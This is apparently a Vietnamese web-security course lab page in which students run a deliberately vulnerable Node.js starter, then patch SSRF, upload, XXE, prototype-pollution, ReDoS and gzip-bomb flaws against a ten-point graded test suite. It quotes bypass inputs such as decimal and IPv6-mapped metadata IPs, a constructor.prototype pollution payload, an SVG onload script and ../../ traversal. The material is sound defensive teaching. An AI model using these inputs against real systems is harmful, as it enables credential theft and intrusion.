    <li><strong>IPv4-mapped IPv6 (<code>::ffff:0:0/96</code>) &amp; NAT64 (<code>64:ff9b::/96</code>):</strong> Các định dạng và cầu nối IPv6&rarr;IPv4 bọc một địa chỉ IPv4 bên trong IPv6 (ví dụ <code>::ffff:169.254.169.254</code> hay <code>64:ff9b::a9fe:a9fe</code> đều dẫn tới <code>169.254.169.254</code>), giúp kẻ tấn công lách qua bộ lọc chỉ kiểm IPv4.</li>
  </ul>
</div>

<h3>Mã khởi đầu — chạy và chứng kiến 10 lỗ hổng Chương 6 đánh sập LabFlow</h3>
<p>Trước khi viết dòng code vá lỗi nào, hãy chạy tệp khởi đầu cố ý cài sẵn lỗ hổng <code>chay/sec-6-5-lab/01-starter-lo-hong.mjs</code> để tận mắt chứng kiến từng mũi tấn công vượt rào ngay trên máy bạn. Toàn bộ chạy khép kín trong tiến trình Node.js cục bộ không cần mở cổng mạng, nên chạy giống hệt nhau trên macOS, Windows, Linux và mọi máy CI.</p>

<pre><code class="language-bash">node chay/sec-6-5-lab/01-starter-lo-hong.mjs</code></pre>

<div class="out">=== LAB 6 STARTER — TAI HIEN 10 LO HONG CHUONG 6 TREN BAN LOI ===
[1] SSRF IP thap phan (2852039166): status=200, leaked=true
[2] SSRF qua 302 Open Redirect: status=200, finalUrl=http://169.254.169.254/latest/meta-data/iam/security-credentials/labflow-ec2
[3] Upload SVG + Path Traversal: status=200, savedPath=/var/www/public/uploads/../../public/evil.svg, CT=image/svg+xml
[4] Presign complete loi: claimedBy=attacker-eve, realOwner=student-bob | oversizeStillInBucket=true
[5] XXE (mo phong): status=200, leakedRoom=DB_PASS=demo_secret_123
[6] Prototype Pollution (V8 that): ({}).isAdmin=true (da don sach trong finally)
[7] ReDoS ^([a-zA-Z0-9]+)+$ voi 24 ky tu: ok=false, elapsedMs=686.05ms
[8] Gzip Bomb: 2068B -&gt; 2097152B | Pagination limit=999999 -&gt; returned=1500</div>

<p>Hãy đọc kỹ từng vết hở hiện rõ trong kết quả chạy thật ở trên:</p>
<ul>
  <li><strong>Dòng [1]–[2]:</strong> Đổi <code>169.254.169.254</code> sang số thập phân <code>2852039166</code> lập tức vượt qua danh sách đen so chuỗi và rút sạch khoá tạm metadata; một lệnh chuyển hướng <code>302</code> từ chính tên miền trong danh sách trắng cũng rò y hệt.</li>
  <li><strong>Dòng [3]–[4]:</strong> Tệp SVG chứa mã <code>&lt;svg onload="alert(1)"/&gt;</code> leo ngược ra ngoài thư mục upload nhờ <code>../../</code> mà vẫn giữ nguyên kiểu <code>image/svg+xml</code>; trong khi đó <code>attacker-eve</code> nhận vơ được key bài luận của <code>student-bob</code>, còn video 80 MB bị từ chối vẫn nằm lì mãi trong bucket.</li>
  <li><strong>Dòng [5]–[6]:</strong> Khai báo <code>ENTITY</code> trong XML đọc được tệp cấu hình mô phỏng, và hàm <code>unsafeDeepMerge</code> chạy thật trên máy ảo V8 đã lật <code>({}).isAdmin</code> thành <code>true</code> cho mọi object trống trong tiến trình (đã dọn sạch ngay trong <code>finally</code>).</li>
  <li><strong>Dòng [7]–[8]:</strong> Chỉ 24 ký tự đã làm đông cứng Event Loop đơn luồng của Node.js tới <strong>686.05 ms</strong> trên regex <code>^([a-zA-Z0-9]+)+&#36;</code> (thêm 4 chữ <code>a</code> nữa là vượt quá 10 giây!); quả bom gzip vỏn vẹn 2.068 byte bung gấp 1.014 lần thành 2.097.152 byte trong RAM; còn <code>limit=999999</code> đổ nguyên 1.500 phòng ra một lượt.</li>
</ul>

<div class="callout ok">
  <p><strong>Giải thích nhanh cú pháp JavaScript nâng cao dùng trong bài lab:</strong></p>
  <ul>
    <li><code>(((p[0] &lt;&lt; 24) &gt;&gt;&gt; 0) | ...) &gt;&gt;&gt; 0</code> đổi địa chỉ IPv4 thành số nguyên không dấu 32-bit. Trong JavaScript, phép dịch bit cho ra số 32-bit <em>có dấu</em> (ví dụ <code>192.x.x.x</code> bị thành số âm), nên phép dịch phải không dấu <code>&gt;&gt;&gt; 0</code> ép nó về số dương để so mặt nạ mạng CIDR chính xác.</li>
    <li><code>buf.readUInt32BE(16)</code> đọc 4 byte bắt đầu từ vị trí 16 theo thứ tự byte lớn trước (Big-Endian) thành số nguyên dương 32-bit — đúng chuẩn định dạng khối <code>IHDR</code> của tệp PNG (byte 16–19 là chiều rộng, byte 20–23 là chiều cao).</li>
    <li><code>Object.create(null)</code> tạo một từ điển thuần không có nguyên mẫu cha (<code>__proto__</code> hay <code>constructor</code>), còn <code>Object.hasOwn(obj, key)</code> chỉ kiểm tra thuộc tính riêng của chính đối tượng đó mà không leo lên <code>Object.prototype</code>.</li>
  </ul>
</div>

<h3>Gợi ý theo 3 bậc — kẹt mới đọc tầng tiếp theo</h3>
<p>Hãy tự bắt tay viết <code>my-fix.mjs</code> từ tệp khởi đầu và ghi chú Bài 6.1–6.4 trước. Nếu vướng ở chỗ nào, mở dần từng bậc gợi ý bên dưới.</p>

<div class="lz-flow">
  <div class="lz-step">
    <span class="lz-k">Bậc 1 · Kiến trúc</span>
    <span class="lz-t">Kiểm tra byte và ranh giới TRƯỚC khi gọi mạng hoặc phân tích</span>
    <span class="lz-d">Thứ tự quyết định sống còn: kiểm giao thức/tên miền/DNS <em>trước</em> khi mở kết nối mạng; kiểm kích thước thực, magic bytes và chiều rộng/cao PNG <code>IHDR</code> <em>trước</em> khi giải mã hay lưu; kiểm DTD XML, chữ ký HMAC và độ sâu JSON <em>trước</em> khi gọi bộ phân tích; kiểm độ dài thẻ <em>trước</em> khi chạy regex.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">Bậc 2 · 4 khe hở ẩn</span>
    <span class="lz-t">Đóng chặt 4 đường vượt rào mà bộ test luôn soi kỹ</span>
    <span class="lz-d">(1) Với IPv6 ánh xạ IPv4, <code>new URL(&apos;https://[::ffff:169.254.169.254]&apos;).hostname</code> trong Node tự chuẩn hoá sang dạng hex <code>[::ffff:a9fe:a9fe]</code> — nhớ tách cả dạng chấm lẫn dạng hex và thêm dải NAT64 <code>64:ff9b::/96</code>. (2) Luôn chặn cả <code>constructor</code> và <code>prototype</code>, đừng chỉ chặn mỗi <code>__proto__</code>. (3) Trong <code>safePresignContentType</code> phải kiểm cả kiểu MIME lẫn đuôi tên tệp. (4) Trong <code>checkJsonDepthIterative</code>, bỏ qua dấu <code>{</code>/<code>[</code> nằm trong chuỗi và xử lý ký tự thoát <code>&#92;"</code>.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">Bậc 3 · Luồng &amp; mật mã</span>
    <span class="lz-t">Ngắt stream ngay trên từng khúc dữ liệu và kiểm độ dài byte trước timingSafeEqual</span>
    <span class="lz-d">Trong <code>gunzipBounded</code>, nối <code>Readable.from([gzipBuf])</code> vào <code>zlib.createGunzip()</code>, cộng dồn <code>total += chunk.length</code> ở mỗi sự kiện <code>data</code>, và gọi ngay <code>input.destroy()</code> + <code>gunzip.destroy()</code> khi <code>total &gt; maxBytes</code>. Trong <code>timingSafeStringEqual</code>, kiểm <code>bufA.length !== bufB.length</code> trước để <code>crypto.timingSafeEqual</code> không văng lỗi <code>RangeError</code>.</span>
  </div>
</div>

<div class="pitfall co-tieu-de">
  <p><strong>Bẫy — Gọi <code>dns.lookup()</code> kiểm tra trước rồi mới gọi <code>fetch(rawUrl)</code> riêng biệt.</strong> Cách làm này mở toang lỗ hổng tranh chấp thời điểm kiểm tra và thời điểm dùng (Time-of-Check to Time-of-Use — TOCTOU) gọi là <strong>DNS Rebinding (đổi hướng DNS tức thì)</strong>: máy chủ DNS của kẻ tấn công đặt <code>TTL=0</code>, lúc bạn gọi <code>dns.lookup()</code> nó trả IP công khai (<code>93.184.216.34</code>), nhưng vài mili-giây sau khi <code>fetch()</code> tự tra DNS lại thì nó lật sang <code>127.0.0.1</code> hoặc <code>169.254.169.254</code>. Luôn phân giải một lần với <code>{ all: true }</code>, kiểm tra toàn bộ IP trả về và ghim thẳng IP đã duyệt vào tầng kết nối HTTP (qua tuỳ chọn <code>lookup</code> tuỳ biến của <code>node:http</code>/<code>undici</code>) trong khi vẫn giữ nguyên header <code>Host</code> và TLS SNI.</p>
</div>

<h3>Bảng tiêu chí chấm điểm (Rubric — tổng 10 điểm)</h3>
<p>Mỗi dòng bên dưới khớp 1-1 với một bài test tự động trong <code>chay/sec-6-5-lab/03-bo-test-cham-diem.mjs</code>. Để chấm bài trên tệp <code>my-fix.mjs</code> của bạn, hãy sửa khối <code>import</code> ở dòng 8–21 của <code>03-bo-test-cham-diem.mjs</code> (cụ thể là dòng 21):</p>

<pre><code class="language-javascript">// chay/sec-6-5-lab/03-bo-test-cham-diem.mjs (dong 8–21)
import {
  isBlockedIp,
  safeFetchPreview,
  detectRealFileType,
  safePresignContentType,
  createHardenedStorage,
  parseScheduleXmlSafe,
  safeDeepMerge,
  signStatePayload,
  verifySignedState,
  validateTagSafe,
  ingestJsonPayloadSafe,
  listRoomsSafe,
} from &apos;./my-fix.mjs&apos;; // doi tu &apos;./02-loi-giai-va-chuan.mjs&apos;</code></pre>

<p>Sau đó chạy <code>node --test chay/sec-6-5-lab/03-bo-test-cham-diem.mjs</code> bằng trình chạy test tích hợp sẵn của Node.js. Mỗi dòng mở đầu bằng <code>✔</code> là một bài test đạt (kèm thời gian chạy tính bằng mili-giây), dấu <code>✖</code> báo bài test trượt kèm chi tiết sai lệch, còn khối <code>ℹ</code> ở cuối tổng kết số ca chạy/đạt/trượt. Mục tiêu là đạt trọn <strong>10/10</strong> không sót ca nào.</p>

<table>
  <thead>
    <tr><th>Test</th><th>Trụ cột &amp; Bài</th><th>Tiêu chí kiểm chứng</th><th>Điểm</th></tr>
  </thead>
  <tbody>
    <tr><td>#1</td><td>SSRF · 6.1</td><td>Chặn giao thức khác <code>https:</code>, tên miền ngoài danh sách trắng, IP trực tiếp/thập phân/viết tắt/IPv4-mapped IPv6; <code>isBlockedIp</code> chặn đủ loopback, RFC 1918, CGNAT, IMDS, ULA, link-local &amp; NAT64.</td><td>1,0</td></tr>
    <tr><td>#2</td><td>SSRF · 6.1</td><td>Chặn chuyển hướng <code>302</code> từ host nằm trong allowlist, chặn DNS trả kèm bất kỳ IP nội bộ nào, ghim IP chống DNS Rebinding; URL hợp lệ trả <code>200</code>.</td><td>1,0</td></tr>
    <tr><td>#3</td><td>Upload · 6.2</td><td>Kiểm magic bytes PNG/JPEG/PDF thật, chặn SVG/HTML và tệp nén ZIP giả dạng (<code>415 ARCHIVE_NOT_ALLOWED</code>), bỏ tên tệp chứa <code>../../</code> &amp; Unicode RTL sang khoá UUID phía server.</td><td>1,0</td></tr>
    <tr><td>#4</td><td>Upload · 6.2</td><td>Chặn bom điểm ảnh PNG 20000&times;20000 (<code>413 PIXEL_FLOOD_BLOCKED</code>), gắn header <code>nosniff</code> + <code>attachment</code>, và hạ HTML/SVG/JS/XML trong <code>safePresignContentType</code>.</td><td>1,0</td></tr>
    <tr><td>#5</td><td>Upload · 6.2</td><td>Presign <code>/complete</code> kiểm chủ sở hữu (<code>403 KEY_NOT_OWNED</code>) và xoá ngay object quá cỡ khỏi kho (<code>413</code>, <code>deletedOrphan: true</code>).</td><td>1,0</td></tr>
    <tr><td>#6</td><td>Parsing · 6.3</td><td>Chặn XXE (<code>file://</code>) và XML Bomb (<code>DOCTYPE</code>/<code>ENTITY</code>) bằng <code>400 ERR_XML_DTD_FORBIDDEN</code> trong khi vẫn đọc sạch <code>&lt;schedule&gt;&lt;room&gt;</code> hợp lệ.</td><td>1,0</td></tr>
    <tr><td>#7</td><td>Parsing · 6.3</td><td>Chặn cả <code>__proto__</code> lẫn <code>constructor.prototype</code> trong <code>safeDeepMerge</code> (giữ <code>({}).isAdmin === undefined</code>), dùng <code>Object.create(null)</code> và chặn token trạng thái HMAC bị sửa.</td><td>1,0</td></tr>
    <tr><td>#8</td><td>DoS · 6.4</td><td>Áp trần độ dài thẻ (&le; 64) và regex tuyến tính để chuỗi độc hại <code>&apos;a&apos;.repeat(35) + &apos;!&apos;</code> xử lý xong dưới 5 ms.</td><td>1,0</td></tr>
    <tr><td>#9</td><td>DoS · 6.4</td><td>Ngắt sớm bom gzip 2 MB ngay tại mốc 16 KB (<code>413 ERR_DECOMPRESSED_TOO_LARGE</code>) và chặn JSON lồng 200 tầng bằng bộ quét lặp trước <code>JSON.parse</code> (<code>400 ERR_JSON_TOO_DEEP</code>).</td><td>1,0</td></tr>
    <tr><td>#10</td><td>DoS · 6.4</td><td>Kẹp <code>limit=999999</code> xuống <code>50</code>, chặn mảng lọc &gt; 20 thẻ (<code>400</code>) và dùng <code>Set</code> (<code>O(n+m)</code>) khi lọc.</td><td>1,0</td></tr>
    <tr><td colspan="3"><strong>Tổng cộng</strong></td><td><strong>10,0</strong></td></tr>
  </tbody>
</table>

<h3>Bên Spring Boot / Java: 4 lớp phòng thủ nhập liệu phía máy chủ tương đương</h3>
<p>Nếu dự án ở trường hay khi thực tập (OJT) dùng Spring Boot 3 / Java, cả 4 nguy cơ phía máy chủ đều y hệt — chỉ khác công cụ cấu hình. Hãy nhớ 3 chi tiết tinh tế riêng của Java đã học từ Bài 6.1–6.4: (1) <code>HttpClient</code> chuẩn JDK với <code>Redirect.NEVER</code> chặn được redirect và cho phép kiểm dải IP trước, nhưng bản thân JDK vẫn tự phân giải lại DNS nên cần egress proxy nếu muốn chặn triệt để DNS Rebinding; (2) cấu hình <code>server.tomcat.max-http-form-post-size</code> chỉ giới hạn form <code>application/x-www-form-urlencoded</code> chứ <strong>không</strong> chặn JSON <code>@RequestBody</code> — nên phải giới hạn JSON bằng <code>OncePerRequestFilter</code>; và (3) Spring Boot 3.0.x vẫn dùng SnakeYAML 1.33, chỉ từ 3.1+ mới lên 2.x, nhưng luôn truyền tường minh <code>SafeConstructor</code> vẫn là thói quen an toàn nhất cho YAML ngoài (đoạn mã dưới đây chỉ minh hoạ, không chạy trong lab Node.js; cùng hành vi với bản vá LabFlow ở trên):</p>

<pre><code class="language-java">// Cau hinh minh hoa Spring Boot 3 / Java tuong duong Chuong 6 (khong chay trong lab Node.js)
// 1. SSRF (6.1): tat redirect + kiem du dai private/CGNAT/link-local/ULA/NAT64 (khong chi isSiteLocalAddress)
// Luu y: JDK HttpClient van tu phan giai lai DNS; de chan triet de DNS Rebinding can di qua egress proxy.
HttpClient safeHttp = HttpClient.newBuilder()
    .followRedirects(HttpClient.Redirect.NEVER)
    .connectTimeout(Duration.ofSeconds(3))
    .build();

// 2. Tai file an toan (6.2): soi magic bytes tu InputStream, bo ten tep client, ep attachment + nosniff
@PostMapping("/api/uploads")
public ResponseEntity&lt;Map&lt;String, String&gt;&gt; upload(@RequestParam("file") MultipartFile file) throws IOException {
    byte[] head = file.getInputStream().readNBytes(24);
    if (!isValidPngOrPdfMagic(head)) {
        return ResponseEntity.status(415).body(Map.of("error", "UNSUPPORTED_MAGIC_BYTES"));
    }
    String safeKey = "uploads/" + UUID.randomUUID() + ".png";
    // Luu len bucket R2/S3; khi tra tep kem X-Content-Type-Options: nosniff va ContentDisposition.attachment()
    return ResponseEntity.status(201).body(Map.of("objectKey", safeKey));
}

// 3. XML, YAML &amp; do sau JSON an toan (6.3 &amp; 6.4): cam DOCTYPE, dung SafeConstructor, khoa do sau Jackson
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);

Yaml safeYaml = new Yaml(new SafeConstructor(new LoaderOptions()));

@Bean
Jackson2ObjectMapperBuilderCustomizer strictJsonLimits() {
    return builder -&gt; builder.postConfigurer(mapper -&gt;
        mapper.getFactory().setStreamReadConstraints(
            StreamReadConstraints.builder().maxNestingDepth(16).maxStringLength(16_384).build()
        )
    );
}

// 4. Chong DoS &amp; phan trang (6.4): luong tu chiem huu ++ trong Java chan quay lui; gioi han Pageable
// application.properties: spring.data.web.pageable.max-page-size=50
private static final Pattern SAFE_TAG = Pattern.compile("^[a-zA-Z0-9]++(?:-[a-zA-Z0-9]++)*$");</code></pre>

<div class="callout ok">
  <p><strong>Giải thích nhanh cú pháp Java:</strong> <code>@Bean</code> đăng ký đối tượng do Spring quản lý; <code>Jackson2ObjectMapperBuilderCustomizer</code> gắn thêm giới hạn vào bộ đọc JSON mặc định của Spring Boot mà không ghi đè cấu hình sẵn có; còn dấu <code>++</code> (possessive quantifier — lượng từ chiếm hữu) bảo bộ máy regex của Java &ldquo;khớp rồi thì tuyệt đối không quay lui&rdquo; — tính năng Java hỗ trợ sẵn còn JavaScript thì chưa có.</p>
</div>

<h3>Góc thực tế: liên hệ sự cố thật, &ldquo;nếu… thì sao&rdquo; và ở công ty làm thế nào</h3>
<p>Từng bài test trong lab này đều bắt nguồn từ các vụ rò rỉ và sự cố sập hệ thống có thật trên thế giới mà bạn đã phân tích ở Bài 6.1–6.4:</p>
<ul>
  <li><strong>SSRF (Bài 6.1):</strong> Trong vụ <strong>Capital One (2019)</strong>, SSRF qua tường lửa WAF cấu hình sai trên AWS EC2 cho phép kẻ tấn công gọi EC2 IMDSv1 (<code>169.254.169.254</code>) và lấy khoá tạm của IAM Role quá quyền để đọc dữ liệu S3 (thúc đẩy AWS ra mắt IMDSv2 theo phiên vào tháng 11/2019). Trong vụ <strong>Microsoft Exchange ProxyLogon (2021)</strong>, SSRF không cần đăng nhập (<code>CVE-2021-26855</code>) ghép chuỗi với ghi tệp tuỳ ý (<code>CVE-2021-27065</code>) dẫn tới chạy mã từ xa trên hàng loạt máy chủ mail tự vận hành. Trong <strong>OWASP Top 10:2025</strong>, SSRF được gộp vào <strong>A01:2025 Broken Access Control</strong> (trước là <strong>A10:2021</strong>).</li>
  <li><strong>Tải file không an toàn (Bài 6.2):</strong> <strong>WP File Manager (2020 — <code>CVE-2020-25213</code>)</strong> cho phép tải tệp <code>.php</code> thẳng vào thư mục webroot không cần đăng nhập dẫn tới RCE; <strong>GitLab + ExifTool (2021 — <code>CVE-2021-22205</code> &amp; <code>CVE-2021-22204</code>)</strong> bị RCE chỉ từ việc đọc metadata của ảnh người dùng tải lên; còn <strong>Zip Slip (2018 — <code>CWE-22</code>)</strong> đánh sập hàng loạt thư viện giải nén Java, Node.js, Python, Go qua đường dẫn <code>../../</code> bên trong tệp nén.</li>
  <li><strong>Phân tích dữ liệu nguy hiểm (Bài 6.3):</strong> <strong>Apache Struts 2 REST (2017 — <code>CVE-2017-9805</code>)</strong> bị RCE không cần đăng nhập qua giải tuần tự hoá XML bằng XStream không giới hạn kiểu; <strong>Lodash <code>defaultsDeep</code> (2019 — <code>CVE-2019-10744</code>, vá ở 4.17.12)</strong> dính Prototype Pollution qua đường <code>constructor.prototype</code>; <strong>Kibana Timelion (2019 — <code>CVE-2019-7609</code>)</strong> biến Prototype Pollution thành RCE qua gadget <code>env</code>/<code>shell</code> của <code>child_process</code>; và <strong>SnakeYAML (<code>CVE-2022-1471</code>)</strong> khởi tạo class Java tuỳ ý từ thẻ YAML.</li>
  <li><strong>Tự gây DoS trong code (Bài 6.4):</strong> Một luật regex quay lui trên WAF đã đẩy CPU <strong>Cloudflare</strong> toàn cầu lên 100%, gây gián đoạn khoảng 27 phút ngày <strong>02/07/2019</strong>; một regex cắt khoảng trắng làm <strong>Stack Overflow</strong> sập khoảng 34 phút ngày <strong>20/07/2016</strong>; các gói npm phổ biến như <code>semver</code> (<code>CVE-2022-25883</code>) cũng từng phải vá ReDoS; còn tệp <code>zbsm.zip</code> (David Fifield, 2019) chứng minh ~42 KB nén không đệ quy có thể bung ra tới ~5,5 GB.</li>
</ul>

<div class="note-ct">
  <p><strong>Bài học từ một dự án sinh viên thật đang chạy production:</strong> Hai ghi chép thật trong sổ lỗi nội bộ nối thẳng vào bài lab này. Thứ nhất (<strong>14/11/2026</strong> — phát hiện khi tái hiện trên lab MinIO, chưa ghi nhận bị khai thác trên production): hai luồng URL ký sẵn (presigned URL) tải lên R2 đã ký nguyên kiểu <code>Content-Type</code> client tự khai (cho phép HTML/SVG/JS nằm chung bucket media với đúng kiểu chủ động), tuyến <code>/complete</code> chấp nhận key không thuộc người gọi (khiến cron dọn hàng hết hạn có thể xoá nhầm object của người khác), và tệp quá cỡ bị từ chối nhưng object vẫn nằm lại vĩnh viễn trong bucket. Bản sửa gom chốt <code>safePresignContentType()</code> (hạ HTML/SVG/JS/XML theo kiểu hoặc đuôi xuống <code>application/octet-stream</code>), kiểm <code>keyBelongsToUser</code> (<code>403 KEY_NOT_OWNED</code>), xoá ngay object quá cỡ ở <code>/complete</code> và kiểm lại chủ trong cron — chính là bài kiểm Test #4 và Test #5 trong lab! Thứ hai (<strong>02/07/2026</strong> &amp; <strong>15/11/2026</strong>): khi đưa lời gọi API bên thứ ba sang proxy backend phải ghi cứng địa chỉ gốc đối tác thay vì nhận URL tự do từ client, và mọi phép so sánh secret/HMAC nội bộ phải dùng <code>crypto.timingSafeEqual</code> (so độ dài byte trước) thay vì <code>===</code>.</p>
</div>

<p><strong>Ba tình huống &ldquo;nếu… thì sao&rdquo; rất hay gặp khi làm đồ án và đi làm:</strong></p>
<ul>
  <li><strong>Nếu ứng dụng của bạn bắt buộc phải tải xem trước liên kết công khai bất kỳ (như khung xem trước link mạng xã hội) nên không cố định được danh sách trắng tên miền thì sao?</strong> Bạn vẫn giữ toàn bộ các lớp còn lại: chỉ cho <code>http:</code>/<code>https:</code> cổng <code>80</code>/<code>443</code>, phân giải DNS với <code>{ all: true }</code>, chặn mọi dải IP nội bộ/dự phòng/link-local/CGNAT/ULA/NAT64, ghim IP đã duyệt vào socket, tắt redirect (hoặc kiểm lại từng bước nhảy với giới hạn cực thấp), đặt timeout + trần byte phản hồi chặt, và đẩy luồng gọi ngoài qua một egress proxy cách ly hoàn toàn khỏi VPC và dịch vụ metadata đám mây.</li>
  <li><strong>Nếu giảng viên yêu cầu cho sinh viên nộp tệp <code>.docx</code> hoặc <code>.xlsx</code> (vốn là tệp ZIP bên trong chứa XML) thì sao?</strong> Đừng bao giờ mở cửa ZIP/XML âm thầm ở tuyến upload chung. Tách riêng tuyến cho tài liệu văn phòng: kiểm magic bytes + kích thước, nếu cần giải nén thì chuẩn hoá đường dẫn từng entry chống Zip Slip, tắt DTD/XXE trên mọi trình đọc XML, cất tệp gốc trên tên miền object storage riêng không mang cookie, và trả về kèm <code>Content-Disposition: attachment</code> + <code>X-Content-Type-Options: nosniff</code>.</li>
  <li><strong>Nếu nghiệp vụ cần một biểu thức chính quy phức tạp khó tự nhẩm xem có quay lui hay không thì sao?</strong> Luôn áp trần độ dài chuỗi đầu vào trước, quét tự động bằng công cụ kiểm ReDoS (như <code>recheck</code> hay luật Semgrep), hoặc chạy bằng bộ máy tuyến tính (như gói npm <code>re2</code> bọc Google RE2 — lưu ý RE2 không hỗ trợ backreference/lookaround) thay vì đặt niềm tin vào bộ máy quay lui V8 trước dữ liệu ngoài.</li>
</ul>

<table>
  <thead>
    <tr><th>Cách làm CHƯA ĐỦ mà nhiều người tưởng đã an toàn</th><th>Vì sao vẫn bị xuyên thủng</th><th>Cách làm ĐÚNG chuẩn production</th></tr>
  </thead>
  <tbody>
    <tr><td>Chặn <code>127.0.0.1</code> và <code>169.254.169.254</code> bằng so chuỗi</td><td>Bị vượt qua bằng số thập phân <code>2852039166</code>, viết tắt <code>127.1</code>, IPv6 <code>[::ffff:169.254.169.254]</code>, redirect <code>302</code> và DNS Rebinding</td><td>Danh sách trắng tên miền + phân tích URL + kiểm hết DNS với đủ dải CIDR cấm + ghim IP + tắt redirect</td></tr>
    <tr><td>Chỉ dùng <code>file-type</code> / magic bytes kiểm ảnh tải lên</td><td>Tệp đa dạng (Polyglot: đầu PNG hợp lệ + đuôi HTML/JS) và bom điểm ảnh PNG 20000&times;20000 vẫn lọt qua</td><td>Kiểm magic bytes + kích thước pixel + tái mã hoá ảnh (Sharp) + khoá UUID trên tên miền R2/S3 riêng không cookie + <code>nosniff</code></td></tr>
    <tr><td>Chỉ chặn mỗi khoá <code>__proto__</code> khi gộp object đệ quy</td><td>Bị vượt ngay bằng <code>{&quot;constructor&quot;:{&quot;prototype&quot;:{&quot;isAdmin&quot;:true}}}</code> (y hệt lỗ Lodash <code>CVE-2019-10744</code>)</td><td>Chặn cả <code>__proto__</code>, <code>constructor</code> và <code>prototype</code> ở mọi tầng, dùng <code>Object.create(null)</code>, hoặc xác thực schema chặt bằng Zod</td></tr>
    <tr><td>Bọc regex chậm trong <code>Promise.race</code> + <code>setTimeout</code></td><td>Regex chạy đồng bộ (synchronous) khoá cứng luồng Event Loop duy nhất của Node.js, hàm hẹn giờ không kịp chạy cho tới khi regex xong</td><td>Dùng regex tuyến tính + trần độ dài đầu vào, hoặc RE2 / luồng Worker tách biệt có <code>terminate()</code></td></tr>
    <tr><td>Chỉ kiểm tra header <code>Content-Length</code> để giới hạn kích thước body</td><td>Bị qua mặt bởi <code>Transfer-Encoding: chunked</code> (không có <code>Content-Length</code>) và bom nén <code>Content-Encoding: gzip</code> (2 KB bung thành 2 MB+)</td><td>Đếm byte thật trên từng mảnh stream nhận vào và cả sau khi giải nén; ngắt ngay bằng mã <code>413</code></td></tr>
  </tbody>
</table>

<div class="pitfall co-tieu-de">
  <p><strong>Bẫy — Tin rằng <code>setTimeout</code> / <code>Promise.race</code> ngắt được ReDoS, hoặc chỉ soi <code>Content-Length</code> là chặn được payload khổng lồ.</strong> Vì JavaScript chạy regex đồng bộ trên chính luồng Event Loop chính, callback của <code>setTimeout</code> nằm kẹt trong hàng đợi cho đến khi phép quay lui hàm mũ kết thúc — nó không bao giờ huỷ được regex đang chạy. Tương tự, chỉ đọc <code>req.headers[&apos;content-length&apos;]</code> sẽ bó tay trước yêu cầu <code>Transfer-Encoding: chunked</code> và bom giải nén <code>Content-Encoding: gzip</code>. Luôn khoá độ phức tạp regex + độ dài đầu vào ngay từ đầu, và đếm byte thực trên stream cả trước lẫn sau khi <code>gunzip</code>.</p>
</div>

<h4>Ở công ty làm thế nào</h4>
<ol>
  <li><strong>Gom toàn bộ điểm hút nguy hiểm (dangerous sinks) về hàm bọc dùng chung:</strong> Trong review Pull Request, đội ngũ cấm gọi trần <code>fetch(userUrl)</code>, lưu <code>multer</code> thẳng vào đĩa webroot, gộp JSON đệ quy tự chế hay đặt <code>express.json({ limit: &apos;50mb&apos; })</code> toàn cục — thay bằng các hàm dùng chung như <code>safeFetch()</code>, <code>safePresignContentType()</code>, Zod strict và khoá bằng luật ESLint/Semgrep (<a href="/courses/devsecops">khoá DevSecOps</a>).</li>
  <li><strong>Phòng thủ nhiều tầng giữa hạ tầng và mã nguồn:</strong> Nginx ép <code>client_max_body_size</code> cùng các timeout header/body (<a href="/courses/nginx">khoá Nginx</a>); máy chủ cloud bắt buộc AWS IMDSv2 với <code>HttpPutResponseHopLimit=1</code> và tường lửa chiều đi (egress firewall — <a href="/courses/cloud-aws">khoá Cloud Fundamentals (AWS)</a>); tệp người dùng nằm trên tên miền object storage tách biệt không mang cookie (<a href="/courses/object-storage">khoá Object Storage (Cloudflare R2)</a>).</li>
  <li><strong>Bộ test hồi quy tự động chạy trên mọi PR:</strong> Toàn bộ 4 nhóm lỗ hổng Chương 6 được khoá bằng test tự động (như <code>03-bo-test-cham-diem.mjs</code>) kiểm chứng từ SSRF, magic bytes, sở hữu key presign, XXE/Prototype Pollution tới ReDoS, bom gzip và trần phân trang (<a href="/courses/testing">khoá Testing</a>; và ngay trong khoá Web Security này là <a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">Bài 10.1 — Checklist bảo mật</a> &amp; <a href="/courses/web-security/learn?lessonSlug=sec-11-3-test">Bài 11.3 — Test hồi quy</a>).</li>
</ol>

<h4>Phỏng vấn viên sẽ hỏi</h4>
<ul>
  <li><strong>Câu 1: &ldquo;Bên anh đã gọi <code>dns.lookup()</code> kiểm tra không thuộc <code>127.0.0.0/8</code> và <code>169.254.0.0/16</code> rồi mới gọi <code>fetch(url)</code>. Kẻ tấn công vẫn khai thác SSRF bằng cách nào?&rdquo;</strong><br><em>Trả lời ngắn:</em> Ba đường: (1) <strong>DNS Rebinding (TOCTOU)</strong> — DNS kẻ tấn công trả IP công khai lúc kiểm tra rồi lật sang <code>169.254.169.254</code> lúc <code>fetch</code> phân giải lại; (2) <strong>chuyển hướng HTTP <code>302</code></strong> — tên miền hợp lệ điều hướng sang IP nội bộ nếu không tắt hoặc không kiểm lại từng bước nhảy; và (3) <strong>sót dải IP</strong> — quên <code>{ all: true }</code>, bỏ sót IPv6 ánh xạ IPv4 (<code>::ffff:169.254.169.254</code>), CGNAT (<code>100.64.0.0/10</code>) hoặc ULA (<code>fc00::/7</code>). Khắc phục bằng cách ghim thẳng IP đã duyệt vào socket và tắt tự động theo redirect.</li>
  <li><strong>Câu 2: &ldquo;Vì sao kiểm tra đuôi tệp và <code>Content-Type</code> (thậm chí chỉ kiểm magic bytes) vẫn chưa đủ cho tính năng tải ảnh đại diện?&rdquo;</strong><br><em>Trả lời ngắn:</em> Đuôi tệp và <code>Content-Type</code> do client tự bịa; tệp SVG thực chất là XML chạy được JavaScript nếu mở trực tiếp trên cùng nguồn; còn riêng magic bytes vẫn không chặn được tệp Polyglot, rò toạ độ GPS trong EXIF hay bom điểm ảnh PNG/JPEG làm tràn RAM. Chuẩn production phải kiểm magic bytes + giới hạn pixel, tái mã hoá ảnh (bỏ metadata/mã ẩn), lưu bằng khoá UUID trên tên miền object storage tách biệt không cookie, và kiểm sở hữu key + xoá object quá cỡ ngay ở <code>/complete</code>.</li>
